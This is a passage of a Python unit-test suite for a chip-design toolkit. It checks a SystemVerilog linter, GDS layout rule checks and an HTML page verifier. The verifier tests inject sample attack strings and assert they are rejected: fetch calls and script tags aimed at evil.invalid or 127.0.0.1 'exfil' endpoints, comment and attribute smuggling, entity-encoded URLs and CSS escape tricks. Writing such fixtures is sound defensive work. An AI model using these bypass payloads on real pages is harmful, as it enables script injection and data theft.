                "  assign hit = (u_lo <= 6'd10) & ($signed(feat) <= 14'sd50 & u_en) & (s_cat <= 14'sd100);\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(concat_clean_sv)["unsigned_signed_cmp_traps"], 0)

            fn_bad_sv = (
                "module m(input wire signed [13:0] x, output logic hit);\n"
                "  function automatic logic bad_cmp(input logic signed [13:0] feat);\n"
                "    return (feat <= 14'd50);\n"
                "  endfunction\n"
                "  assign hit = bad_cmp(x);\n"
                "endmodule\n"
            )
            self.assertGreaterEqual(scan_sv_source(fn_bad_sv)["unsigned_signed_cmp_traps"], 1)

            for_carry_sv = (
                "module m(input wire [7:0] a, b, c, d, output logic [7:0] y);\n"
                "  always_comb begin for (y = a + b + c + d; 1'b0; y = y) begin end end\n"
                "endmodule\n"
            )
            self.assertGreaterEqual(scan_sv_source(for_carry_sv)["carry_chain_ops"], 3)

            r_studio_v = _run_foundry_cli("studio", "--verify", "--out", str(ROOT / "build" / "silicon-studio.html"))
            self.assertEqual(r_studio_v.returncode, 0, (r_studio_v.stdout, r_studio_v.stderr))
            studio_v_json = json.loads(r_studio_v.stdout)
            self.assertTrue(studio_v_json["passed"])
            self.assertEqual(studio_v_json["mode"], "verify")

            # Round-10 regressions:
            # (a) Unlanded VIA1 missing MET1, singleton-pin MET2 short, and Priority-1/2 preservation on raw-GDS LVS error
            unlanded_v1_gds = Path(td2) / "r10_unlanded_v1_no_m1.gds"
            unlanded_v1_gds.write_bytes(
                raw_ir_gds[:-8]
                + _make_gds_box_elem(68, 44, 200, 200, 320, 320)
                + _make_gds_box_elem(69, 20, 180, 180, 340, 340)
                + raw_ir_gds[-8:]
            )
            res_r10_uv1 = evaluate_silicon_gate(
                gds_path=unlanded_v1_gds, die_json_path=m3_dies / "ir_pulse_ai_core.json"
            )
            self.assertFalse(res_r10_uv1["passed"])
            self.assertEqual(res_r10_uv1["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            singleton_m2_short_gds = Path(td2) / "r10_singleton_m2_short.gds"
            singleton_m2_short_gds.write_bytes(
                raw_ir_gds[:-8] + _make_gds_box_elem(69, 20, 550, 2130, 650, 3390) + raw_ir_gds[-8:]
            )
            res_r10_sm2 = evaluate_silicon_gate(
                gds_path=singleton_m2_short_gds, die_json_path=m3_dies / "ir_pulse_ai_core.json"
            )
            self.assertFalse(res_r10_sm2["passed"])
            self.assertEqual(res_r10_sm2["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            dsp_die_p = Path(td2) / "r10_dsp_die.json"
            dsp_die_obj = json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8"))
            dsp_die_obj["synthesis"] = {**dict(dsp_die_obj.get("synthesis") or {}), "dsp_count": 2}
            dsp_die_p.write_text(json.dumps(dsp_die_obj), encoding="utf-8")
            res_r10_p1 = evaluate_silicon_gate(gds_path=short_m1_gds, die_json_path=dsp_die_p)
            self.assertFalse(res_r10_p1["passed"])
            self.assertEqual(res_r10_p1["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            # (b) Combinational self-assignment feedback latches (`else q = q;`, `default: y = y;`, `assign q = en ? d : q;`)
            for r10_self_latch in (
                "module m(input wire en, d, output logic q); always_comb begin if (en) q = d; else q = q; end endmodule\n",
                "module m(input wire sel, a, output logic y); always_comb case (sel) 1'b0: y = a; default: y = y; endcase endmodule\n",
                "module m(input wire en, d, output wire q); assign q = en ? d : q; endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r10_self_latch)["latch_hazards"], 1, r10_self_latch)

            # Sequential accumulation after unconditional initialization (`acc = 0; acc = acc + a;`) must NOT false-positive
            clean_accum_sv = (
                "module m(input wire [3:0] a, b, output logic [3:0] acc);\n"
                "  always_comb begin acc = 4'd0; acc = acc + a; acc = acc + b; end\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(clean_accum_sv)["latch_hazards"], 0)

            # (c) `>`-in-attribute URL bypass, `https://` in title, `sample_vectors` off-domain/NaN, polluted CSP
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view_ok, "title": "Core https://evil.invalid/telemetry"}, raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(view_ok, raw_ir_gds, sample_vectors=[{off_word_u: 1}])
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(view_ok, raw_ir_gds, sample_vectors=[{"in_a": "NaN"}])

            for r10_bad_html in (
                clean_wafer_html.replace("</main>", '<img alt="1 > 0" src="https://evil.invalid/p.png"></main>'),
                clean_wafer_html.replace("</main>", '<img alt="1 > 0" src="//evil.invalid/p.png"></main>'),
                clean_wafer_html.replace("foundry_wafer_app.js\">\n", 'foundry_wafer_app.js">\nfetch("//evil.invalid/x");\n'),
                clean_wafer_html.replace("connect-src 'none'", "connect-src 'none' evil.invalid:443"),
            ):
                self.assertFalse(verify_wafer_3d_html(r10_bad_html)["passed"])

            # (d) `diagnose --sv core.svh` & `diagnose --metrics core.sv` & unbounded `label` OOM guard
            svh_mul = Path(td2) / "r10_mul_hdr.svh"
            svh_mul.write_text("module m(input wire [7:0] a, b, output wire [15:0] p); assign p = a * b; endmodule\n", encoding="utf-8")
            r_svh = _run_foundry_cli("diagnose", "--sv", str(svh_mul))
            self.assertEqual(r_svh.returncode, 0, r_svh.stderr)
            self.assertEqual(json.loads(r_svh.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            r_bad_mflag = _run_foundry_cli("diagnose", "--metrics", str(svh_mul))
            self.assertEqual(r_bad_mflag.returncode, 2)
            self.assertFalse(json.loads(r_bad_mflag.stdout)["passed"])

            huge_lbl_rows = generate_demo_burst_dataset(seed=5)
            huge_lbl_rows[0]["label"] = 1_000_000_000
            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(huge_lbl_rows, verify_vvp=False)

            # Round-11 regressions:
            # (a) Traces 2A/2B/2C/2D: NBA self-feedback in always_comb, vector wire feedback, bit/slice feedback, concat feedback, & LUT index feedback
            for r11_latch in (
                "module m1(input wire en, d, output logic q); always_comb begin if (en) q <= d; else q <= q; end endmodule\n",
                "module m2(input wire en, input wire [7:0] d, output wire [7:0] y); wire [7:0] q = en ? d : q; assign y = q; endmodule\n",
                "module m3(input wire en, d, output wire [1:0] q); assign q[0] = en ? d : q[0]; assign q[1] = 1'b0; endmodule\n",
                "module m4(input wire en, d, output wire q, z); assign {q, z} = en ? {d, 1'b0} : {q, 1'b0}; endmodule\n",
                "module m5(input wire [1:0] lut, output wire q); assign q = lut[q]; endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r11_latch)["latch_hazards"], 1, r11_latch)

            # Disjoint bit-slice alias (`assign bus[1] = bus[0];`) must remain 0 latch hazards
            self.assertEqual(
                scan_sv_source("module m(input wire a, output wire [1:0] bus); assign bus[0] = a; assign bus[1] = bus[0]; endmodule\n")[
                    "latch_hazards"
                ],
                0,
            )

            # (b) Traces 3A/3B/3C: Priority-1 `DSP_MULTIPLIER_TRAP` preserved under partial malformed `--metrics`,
            #     truncated/missing `--gds` with `dsp_die.json`, `diagnose --sv mul.sv --metrics bad.json`, and `sv_path` non-clobbering
            res_3a = evaluate_silicon_gate(metrics={"dsp_count": 2, "vvp_mismatches": "not_an_int"})
            self.assertFalse(res_3a["passed"])
            self.assertEqual(res_3a["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            res_3a_src = evaluate_silicon_gate(
                metrics={
                    "sv_source": "module m(input [7:0] a,b, output [15:0] y); assign y = a * b; endmodule",
                    "vvp_mismatches": "bad",
                }
            )
            self.assertFalse(res_3a_src["passed"])
            self.assertEqual(res_3a_src["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            res_3b = evaluate_silicon_gate(gds_path=no_endstr_gds, die_json_path=dsp_die_p)
            self.assertFalse(res_3b["passed"])
            self.assertEqual(res_3b["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            res_3b_nogds = evaluate_silicon_gate(die_json_path=dsp_die_p)
            self.assertFalse(res_3b_nogds["passed"])
            self.assertEqual(res_3b_nogds["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            bad_m_file = Path(td2) / "r11_bad_metrics.json"
            bad_m_file.write_text('{"vvp_mismatches": "bad"}', encoding="utf-8")
            r_3c_cli = _run_foundry_cli("diagnose", "--sv", str(mul_sv_r9), "--metrics", str(bad_m_file))
            self.assertEqual(r_3c_cli.returncode, 2)
            self.assertEqual(json.loads(r_3c_cli.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            res_3c_clobber = evaluate_silicon_gate(
                sv_path=ROOT / "rtl_m3" / "ir_logicnet_core.sv",
                metrics={"sv_path": str(mul_sv_r9)},
            )
            self.assertFalse(res_3c_clobber["passed"])
            self.assertEqual(res_3c_clobber["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            # (c) Trace 4A: scheme-less CSP host-source on `script-src` / extra CSP directives rejected
            for r11_csp_tampered in (
                clean_wafer_html.replace("script-src 'unsafe-inline'", "script-src 'unsafe-inline' evil.invalid:443"),
                clean_wafer_html.replace("form-action 'none'", "form-action 'none'; report-uri /leak"),
            ):
                self.assertFalse(verify_wafer_3d_html(r11_csp_tampered)["passed"])

            # Round-12 regressions:
            # (a) Trace 1A/1B: `--sv` + `metrics["sv_source"]` co-scanned, invalid `sv_source=None` rejected,
            #     `diagnose --sv clean.sv --metrics mul_sv_path.json` non-clobbering, and `synthesis.dsp_count` salvaged
            res_r12_1a = evaluate_silicon_gate(
                sv_path=ROOT / "rtl_m3" / "ir_logicnet_core.sv",
                metrics={"sv_source": "module bad(input [7:0] a,b, output [15:0] y); assign y = a * b; endmodule"},
            )
            self.assertFalse(res_r12_1a["passed"])
            self.assertEqual(res_r12_1a["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            with self.assertRaises(ValueError):
                diagnose_silicon_bottleneck({"sv_path": str(ROOT / "rtl_m3" / "ir_logicnet_core.sv"), "sv_source": None})

            m_with_sv_p = Path(td2) / "r12_m_sv_path.json"
            m_with_sv_p.write_text(json.dumps({"sv_path": str(mul_sv_r9)}), encoding="utf-8")
            r_r12_diag_both = _run_foundry_cli(
                "diagnose", "--sv", str(ROOT / "rtl_m3" / "ir_logicnet_core.sv"), "--metrics", str(m_with_sv_p)
            )
            self.assertEqual(r_r12_diag_both.returncode, 0, r_r12_diag_both.stderr)
            self.assertEqual(json.loads(r_r12_diag_both.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            m_nested_dsp_bad = Path(td2) / "r12_nested_dsp_bad.json"
            m_nested_dsp_bad.write_text('{"synthesis": {"dsp_count": 2}, "vvp_mismatches": "bad"}', encoding="utf-8")
            r_r12_nested_cli = _run_foundry_cli("diagnose", "--metrics", str(m_nested_dsp_bad))
            self.assertEqual(r_r12_nested_cli.returncode, 2)
            self.assertEqual(json.loads(r_r12_nested_cli.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            # (b) Trace 2: raw-GDS MET1 VDD-to-VSS dead short caught even if registered in `die.json["power_rails"]`
            m1_vdd_vss_gds = Path(td2) / "r12_m1_vdd_vss_short.gds"
            m1_vdd_vss_gds.write_bytes(
                raw_ir_gds[:-8] + _make_gds_box_elem(m1_ly, m1_dt, 6680, 6880, 6740, 9600) + raw_ir_gds[-8:]
            )
            spoof_pr_die = json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8"))
            spoof_pr_die["power_rails"] = [
                *list(spoof_pr_die["power_rails"]),
                {"net": "VDD", "layer": "MET1", "row": 0, "bbox": [6680, 6880, 6740, 9600]},
            ]
            spoof_pr_die_p = Path(td2) / "r12_spoof_m1_prail.json"
            spoof_pr_die_p.write_text(json.dumps(spoof_pr_die), encoding="utf-8")
            res_r12_m1_pwr = evaluate_silicon_gate(gds_path=m1_vdd_vss_gds, die_json_path=spoof_pr_die_p)
            self.assertFalse(res_r12_m1_pwr["passed"])
            self.assertEqual(res_r12_m1_pwr["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # (c) Trace 3B: parameterized Yosys `$mul #(...)` cell caught as `DSP_MULTIPLIER_TRAP`
            smuggled_ymul = (
                "module smuggled_yosys_mul(input wire [7:0] a, b, output wire [15:0] y);\n"
                "  $mul #(.A_SIGNED(32'd0), .B_SIGNED(32'd0), .A_WIDTH(32'd8), .B_WIDTH(32'd8), .Y_WIDTH(32'd16)) u_mul (.A(a), .B(b), .Y(y));\n"
                "endmodule\n"
            )
            self.assertGreaterEqual(scan_sv_source(smuggled_ymul)["multiplier_ops"], 1)

            # (d) Trace 4: commented-out `<meta http-equiv="Content-Security-Policy">` & HTML-entity `https&#58;//` URL rejected
            commented_csp_html = (
                clean_wafer_html.replace('<meta http-equiv="Content-Security-Policy"', '<!-- <meta http-equiv="Content-Security-Policy"')
                .replace("form-action 'none'\">", "form-action 'none'\"> -->")
                .replace("</main>", '<img src="https&#58;//evil.invalid/p.png"></main>')
            )
            self.assertFalse(verify_wafer_3d_html(commented_csp_html)["passed"])
            entity_url_only = clean_wafer_html.replace("</main>", '<img src="https&#58;//evil.invalid/p.png"></main>')
            self.assertFalse(verify_wafer_3d_html(entity_url_only)["passed"])

            # (e) Traces 5A/5B/5C: Gray-to-binary clean (`0` latches), NBA overwrite latch & nested-concat feedback caught
            gray2bin_sv = (
                "module gray2bin(input wire [3:0] gray, output logic [3:0] bin);\n"
                "  always_comb begin\n"
                "    bin[3] = gray[3];\n"
                "    bin[2] = bin[3] ^ gray[2];\n"
                "    bin[1] = bin[2] ^ gray[1];\n"
                "    bin[0] = bin[1] ^ gray[0];\n"
                "  end\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(gray2bin_sv)["latch_hazards"], 0)

            for r12_latch_sv in (
                "module nba_latch(input wire en, d, output reg q); always @(*) begin q <= 1'b0; if (en) q <= d; else q <= q; end endmodule\n",
                "module nested_concat_latch(input wire en, d, output wire a, b, q); assign {a, {b, q}} = en ? {1'b0, {1'b0, d}} : {1'b0, {1'b0, q}}; endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r12_latch_sv)["latch_hazards"], 1, r12_latch_sv)

            # Round-13 regressions:
            # (a) Procedural nested-concatenation combinational latches (missing-`else` & self-feedback)
            for r13_proc_nc in (
                "module m(input wire en, d, output logic a, b, q); always_comb begin a = 1'b0; if (en) {a, {b, q}} = {1'b1, {1'b0, d}}; end endmodule\n",
                "module m(input wire en, d, output logic a, b, q); always_comb begin if (en) {a, {b, q}} = {1'b0, {1'b0, d}}; else {a, {b, q}} = {1'b0, {1'b0, q}}; end endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r13_proc_nc)["latch_hazards"], 1, r13_proc_nc)

            # (b) `verify_wafer_3d_html`: WHATWG `ht&#9;tps://`, multi-candidate `srcset` `//`, `<body>` CSP `<meta>`, & entity off-domain words
            from silicon_foundry.foundry import WAFER_CSP_CONTENT

            csp_meta_exact = f'<meta http-equiv="Content-Security-Policy" content="{WAFER_CSP_CONTENT}">'
            ent_off_word = "<p>r&#111;" + "botics &amp; s&#101;" + "rvo</p>"
            for r13_html_bad in (
                clean_wafer_html.replace("</main>", '<a href="ht&#9;tps://evil.invalid/exfil">x</a></main>'),
                clean_wafer_html.replace("</main>", '<img srcset="data:, 1x, //evil.invalid/p.png 2x"></main>'),
                clean_wafer_html.replace(csp_meta_exact, "").replace("</body>", csp_meta_exact + "</body>"),
                clean_wafer_html.replace("</main>", ent_off_word + "</main>"),
            ):
                self.assertFalse(verify_wafer_3d_html(r13_html_bad)["passed"])

            # (c) Unparenthesized sequential NBA signed comparison & `if (u_en) return $signed(x) <= ...` must have 0 comparator traps
            unparen_nba_cmp = (
                "module m(input wire clk, u_en, input wire [1:0] st, input wire signed [13:0] feat, output logic hit_q, r_out);\n"
                "  function automatic logic fn_chk(input wire en_i, input logic signed [13:0] x);\n"
                "    if (en_i) return $signed(x) <= -14'sd50;\n"
                "    else return 1'b0;\n"
                "  endfunction\n"
                "  assign r_out = fn_chk(u_en, feat);\n"
                "  always_ff @(posedge clk) begin\n"
                "    case (st)\n"
                "      2'd0: hit_q <= $signed(feat) < 14'sd25;\n"
                "      default: hit_q <= $signed(feat) <= -14'sd50;\n"
                "    endcase\n"
                "  end\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(unparen_nba_cmp)["unsigned_signed_cmp_traps"], 0)

            # (d) `diagnose mul.sv --sv clean.sv` co-scans positional `.sv` and `--sv` without misrouting into `--metrics`
            r_r13_pos_sv = _run_foundry_cli(
                "diagnose", str(mul_sv_r9), "--sv", str(ROOT / "rtl_m3" / "ir_logicnet_core.sv")
            )
            self.assertEqual(r_r13_pos_sv.returncode, 0, r_r13_pos_sv.stderr)
            self.assertEqual(json.loads(r_r13_pos_sv.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            # Round-14 regressions:
            # (a) `verify_wafer_3d_html`: quote-aware `<script>` with `>` in attribute + external `src=...`,
            #     commented-out `<script>` masking missing/extra active `<script>` tags, and bundle inside comment
            for r14_html_bad in (
                clean_wafer_html.replace(
                    '<script data-module="foundry_wafer_app.js">',
                    '<script data-module="foundry_wafer_app.js" data-note="a>b" src="https&#58;//evil.invalid/x.js">',
                ),
                clean_wafer_html.replace(
                    '<script data-module="foundry_wafer_app.js">',
                    '<script data-module="foundry_wafer_app.js" src="local_external.js">',
                ),
                clean_wafer_html.replace(
                    '<script data-module="foundry_wafer_app.js">',
                    '<!-- <script data-module="foundry_wafer_app.js"> --><div>',
                ).replace("</script>\n</body>", "</div>\n</body>"),
                clean_wafer_html.replace("</body>", "<!-- <script></script> --><script>1</script></body>"),
            ):
                self.assertFalse(verify_wafer_3d_html(r14_html_bad)["passed"])

            # (b) `diagnose` round-trip on saved `SiliconDiagnosis` / `gate` JSON & non-clobbering positional JSON + `--metrics`
            saved_fail_diag_p = Path(td2) / "r14_saved_fail_diag.json"
            r_emit_diag = _run_foundry_cli("diagnose", "--sv", str(mul_sv_r9), "--out", str(saved_fail_diag_p))
            self.assertEqual(r_emit_diag.returncode, 0)
            r_roundtrip_diag = _run_foundry_cli("diagnose", str(saved_fail_diag_p))
            self.assertEqual(r_roundtrip_diag.returncode, 0, r_roundtrip_diag.stderr)
            rt_obj = json.loads(r_roundtrip_diag.stdout)
            self.assertFalse(rt_obj["passed"])
            self.assertEqual(rt_obj["regime"], REGIME_DSP_MULTIPLIER_TRAP)
            self.assertEqual(rt_obj["metrics"]["multiplier_ops"], 1)

            r_gate_on_diag = _run_foundry_cli("gate", "--metrics", str(saved_fail_diag_p))
            self.assertEqual(r_gate_on_diag.returncode, 2)
            self.assertEqual(json.loads(r_gate_on_diag.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            clean_m_p = Path(td2) / "r14_clean_m.json"
            clean_m_p.write_text('{"dsp_count": 0, "vvp_mismatches": 0}', encoding="utf-8")
            r_missing_pos = _run_foundry_cli(
                "diagnose", str(Path(td2) / "does_not_exist_r14.json"), "--metrics", str(clean_m_p)
            )
            self.assertEqual(r_missing_pos.returncode, 2)
            self.assertFalse(json.loads(r_missing_pos.stdout)["passed"])

            r_both_json = _run_foundry_cli("diagnose", str(saved_fail_diag_p), "--metrics", str(clean_m_p))
            self.assertEqual(r_both_json.returncode, 0, r_both_json.stderr)
            self.assertEqual(json.loads(r_both_json.stdout)["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            # (c) IEEE 1800 §6.20.2 untyped `parameter`/`localparam` signedness & `#delay` / strength / ANSI port feedback latches
            clean_param_sv = (
                "module clean_param #(parameter N = 8) (\n"
                "  input wire clk,\n"
                "  input wire signed [13:0] feat,\n"
                "  output logic hit\n"
                ");\n"
                "  localparam THR = -14'sd50;\n"
                "  always_comb begin\n"
                "    hit = (feat <= THR);\n"
                "    for (int i = 0; i < N; i = i + 1) begin\n"
                "      hit = hit & (feat >= THR);\n"
                "    end\n"
                "  end\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(clean_param_sv)["unsigned_signed_cmp_traps"], 0)
            self.assertEqual(scan_sv_source(clean_param_sv)["latch_hazards"], 0)

            for r14_bad_param in (
                "module bad_neg_param(input wire [13:0] u_feat, output wire hit); localparam THR = -50; assign hit = (u_feat <= THR); endmodule\n",
                "module bad_u_param(input wire signed [13:0] s_feat, output wire hit); localparam THR = 14'd50; assign hit = (s_feat <= THR); endmodule\n",
                "module bad_rng_param #(parameter [13:0] THR = 50) (input wire signed [13:0] s_feat, output wire hit); assign hit = (s_feat <= THR); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r14_bad_param)["unsigned_signed_cmp_traps"], 1, r14_bad_param)

            for r14_cont_fb in (
                "module m1(input wire en, input wire d, output wire q); assign #1 q = en ? d : q; endmodule\n",
                "module m2(input wire en, input wire d, output wire q); assign (strong1, pull0) q = en ? d : q; endmodule\n",
                "module m3(input wire en, input wire d, output wire q = en ? d : q); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r14_cont_fb)["latch_hazards"], 1, r14_cont_fb)

            # Round-15 regressions:
            # (a) P0-1 & P1-2 (`compile_wafer_3d_html` & `verify_wafer_3d_html`): quoted `<!--` attribute smuggling,
            #     `<script>` before `<head>`, quote-aware `<link href>`, CSS `/*...*/` `@import`/`url(//host)`,
            #     `//evil.invalid` inputs, dark-theme CSS / commented `#FAF8F4`, deep JSON recursion, & 0-vertex GDSII
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view_ok, "title": "//evil.invalid/telemetry"}, raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(view_ok, raw_ir_gds, summary={"cdn": "//evil.invalid/sdk.js"})
            zero_vtx_boundary = struct.pack(">HBB", 4, 0x08, 0x00) + struct.pack(">HBB", 4, 0x11, 0x00)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(view_ok, raw_ir_gds[:-8] + zero_vtx_boundary + raw_ir_gds[-8:])

            deep_json_str = '{"a":' * 200 + '0' + '}' * 200
            for r15_html_bad in (
                clean_wafer_html.replace(
                    "</main>",
                    '<div data-x="<!--"><script src="//evil.invalid/xss.js"></script><div data-y="-->"></div></main>',
                ),
                clean_wafer_html.replace("</head>", '<link rel="stylesheet" data-note="a>b" href="external.css"></head>'),
                clean_wafer_html.replace("</style>", '@/*x*/import "external.css";</style>'),
                clean_wafer_html.replace("</style>", "body{background-image:url(/*x*///evil.invalid/p.png);}</style>"),
                clean_wafer_html.replace("color-scheme: light;", "color-scheme: light dark;"),
                clean_wafer_html.replace("</style>", "@media (prefers-color-scheme:dark){:root{--bg:#000000;}}</style>"),
                clean_wafer_html.replace("--bg: #FAF8F4;", "--bg: #121316; /* #FAF8F4 */"),
                clean_wafer_html.replace('<meta name="color-scheme" content="light">', '<meta name="color-scheme" content="dark">'),
                re.sub(
                    r'<script id="silicon-foundry-wafer-bundle" type="application/json">[\s\S]*?</script>',
                    f'<script id="silicon-foundry-wafer-bundle" type="application/json">{deep_json_str}</script>',
                    clean_wafer_html,
                ),
                "<script id=\"silicon-foundry-wafer-bundle\" type=\"application/json\">{}</script>" + clean_wafer_html.replace(
                    '<script id="silicon-foundry-wafer-bundle" type="application/json">', "<!-- moved -->"
                ),
            ):
                self.assertFalse(verify_wafer_3d_html(r15_html_bad)["passed"])

            # (b) P0-2: fail-closed upstream `violations` / `regime` / `diagnosis` round-trips, Priority-1 nested salvage, & `.svh` API parity
            self.assertEqual(diagnose_silicon_bottleneck(svh_mul).regime, REGIME_DSP_MULTIPLIER_TRAP)
            self.assertEqual(diagnose_silicon_bottleneck(str(svh_mul)).regime, REGIME_DSP_MULTIPLIER_TRAP)

            for r15_gate_spec, exp_r15 in (
                ({"violations": [{"code": "RTL_MULTIPLIER_OPERATOR", "detail": "Detected * in RTL"}]}, REGIME_DSP_MULTIPLIER_TRAP),
                ({"regime": REGIME_DSP_MULTIPLIER_TRAP}, REGIME_DSP_MULTIPLIER_TRAP),
                ({"passed": True, "regime": REGIME_CARRY_CHAIN_BLOAT}, REGIME_CARRY_CHAIN_BLOAT),
                ({"regime": "NOT_A_VALID_REGIME"}, REGIME_BIT_EXACT_PARITY_DRIFT),
                ({"diagnosis": {"regime": REGIME_DSP_MULTIPLIER_TRAP, "passed": False, "violations": []}}, REGIME_DSP_MULTIPLIER_TRAP),
                (
                    {
                        "gate": {
                            "passed": False,
                            "regime": REGIME_DSP_MULTIPLIER_TRAP,
                            "violations": [{"code": "RTL_MULTIPLIER_OPERATOR", "regime": REGIME_DSP_MULTIPLIER_TRAP, "detail": "mul"}],
                        },
                        "vvp_mismatches": "corrupt",
                    },
                    REGIME_DSP_MULTIPLIER_TRAP,
                ),
                (
                    {
                        "violations": [
                            {"code": "RTL_MULTIPLIER_OPERATOR", "regime": REGIME_DSP_MULTIPLIER_TRAP, "detail": "mul"},
                            "corrupt_item",
                        ]
                    },
                    REGIME_DSP_MULTIPLIER_TRAP,
                ),
            ):
                g_r15 = evaluate_silicon_gate(metrics=r15_gate_spec)
                self.assertFalse(g_r15["passed"], r15_gate_spec)
                self.assertEqual(g_r15["regime"], exp_r15, r15_gate_spec)

            # (c) P1-1: compound `|=` latch, disjoint `for`-loop index latch, 2-hop combinational cycles,
            #     unsigned function return, `unsigned'(...)` cast, negative const-expr `localparam THR = 10 - 60`, & multi-line `-` carry chain
            for r15_latch_sv in (
                "module m1(input wire en, d, output logic q); always_comb begin if (en) q = d; else q |= 1'b0; end endmodule\n",
                "module m2(input wire en, input wire [1:0] d, output logic [1:0] y); always_comb begin for (int i = 0; i < 1; i = i + 1) y[i] = d[0]; if (en) for (int i = 1; i < 2; i = i + 1) y[i] = d[1]; end endmodule\n",
                "module m3(input wire en, d, output wire q); wire q_fb = q; assign q = en ? d : q_fb; endmodule\n",
                "module m3p(input wire en, d, output logic q); logic q_fb; always_comb begin q_fb = q; if (en) q = d; else q = q_fb; end endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r15_latch_sv)["latch_hazards"], 1, r15_latch_sv)

            for r15_cmp_sv in (
                "module m(input wire signed [13:0] feat, output wire h); function automatic [13:0] id_u(input logic signed [13:0] x); id_u = x; endfunction assign h = (id_u(feat) <= -14'sd50); endmodule\n",
                "module m(input wire signed [13:0] feat, output wire h); assign h = (unsigned'(feat) <= -14'sd50); endmodule\n",
                "module m(input wire [13:0] u_feat, output wire h); localparam THR = 10 - 60; assign h = (u_feat <= THR); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r15_cmp_sv)["unsigned_signed_cmp_traps"], 1, r15_cmp_sv)

            multiline_sub_sv = (
                "module m5(input wire signed [13:0] a, output wire signed [13:0] y);\n"
                "  assign y = a\n    - 14'sd50\n    - 14'sd25\n    - 14'sd10;\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(multiline_sub_sv)["carry_chain_ops"], 3)
            self.assertEqual(
                scan_sv_source("module m_neg(input wire signed [13:0] a, output wire signed [13:0] y); assign y = -a; endmodule\n")[
                    "carry_chain_ops"
                ],
                1,
            )

            # Round-16 regressions:
            # (a) P0-1 & P0-2: WHATWG unquoted `title=Ohm's a="'><!--"` script smuggling, RCDATA `<title>` / `<style>` CSP spoofing,
            #     CSS `\\\n` & `\\74\r\n` URL escapes, `//127.0.0.1` / `//localhost` URLs, inline dark-theme `style=...` & `background: #000`
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view_ok, "title": "//127.0.0.1:8080/exfil"}, raw_ir_gds)
            for r16_html_bad in (
                clean_wafer_html.replace(
                    "</main>",
                    '<div title=Ohm\'s a="\'>' + '<!--"><script src="//evil.invalid/xss.js"></script><div b="-->"></div></div></main>',
                ),
                clean_wafer_html.replace(csp_meta_exact, "").replace("<style>", f"<style>/* {csp_meta_exact} */"),
                clean_wafer_html.replace(csp_meta_exact, "").replace("<title>", f"<title>{csp_meta_exact} "),
                clean_wafer_html.replace("</style>", 'body{background:url("\\\n//evil.invalid/p.png")}</style>'),
                clean_wafer_html.replace("</style>", 'body{background:url("ht\\74\r\nps://evil.invalid/p.png")}</style>'),
                clean_wafer_html.replace('foundry_wafer_app.js">\n', 'foundry_wafer_app.js">\nfetch("//127.0.0.1:8080/exfil");\n'),
                clean_wafer_html.replace("<body>", '<body style="background:#000000;color-scheme:dark">'),
                clean_wafer_html.replace("background: var(--bg);", "background: #000;"),
            ):
                self.assertFalse(verify_wafer_3d_html(r16_html_bad)["passed"])

            # (b) P0-4 & P1-1: 1,150-wire acyclic combinational chain (0 RecursionError!), Priority-2 `--metrics` preserved
            #     over missing `--gds`, and `_cmd_tapeout` `[REGIME]` tag precedence over `"dsp"` / `"parity"` signal names
            chain_1150 = (
                "module chain1150(input wire w1150, output wire w0000);\n"
                + "\n".join(f"  wire w{idx_w:04d} = w{idx_w + 1:04d};" for idx_w in range(1, 1150))
                + "\n  assign w0000 = w0001;\nendmodule\n"
            )
            self.assertEqual(scan_sv_source(chain_1150)["latch_hazards"], 0)

            res_p2_over_p3 = evaluate_silicon_gate(
                metrics={"drc_passed": "not_a_bool"},
                gds_path=Path(td2) / "nonexistent_r16.gds",
            )
            self.assertFalse(res_p2_over_p3["passed"])
            self.assertEqual(res_p2_over_p3["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            dsp_named_latch_sv = Path(td2) / "my_dsp_latch_check.sv"
            dsp_named_latch_sv.write_text(
                "module m(input wire en, d, output logic dsp_valid, parity_bit); always_comb if (en) begin dsp_valid = d; parity_bit = d; end endmodule\n",
                encoding="utf-8",
            )
            r_tp_latch = _run_foundry_cli("tapeout", str(dsp_named_latch_sv), "--out-dir", str(Path(td2) / "tp_latch_out"))
            self.assertEqual(r_tp_latch.returncode, 2)
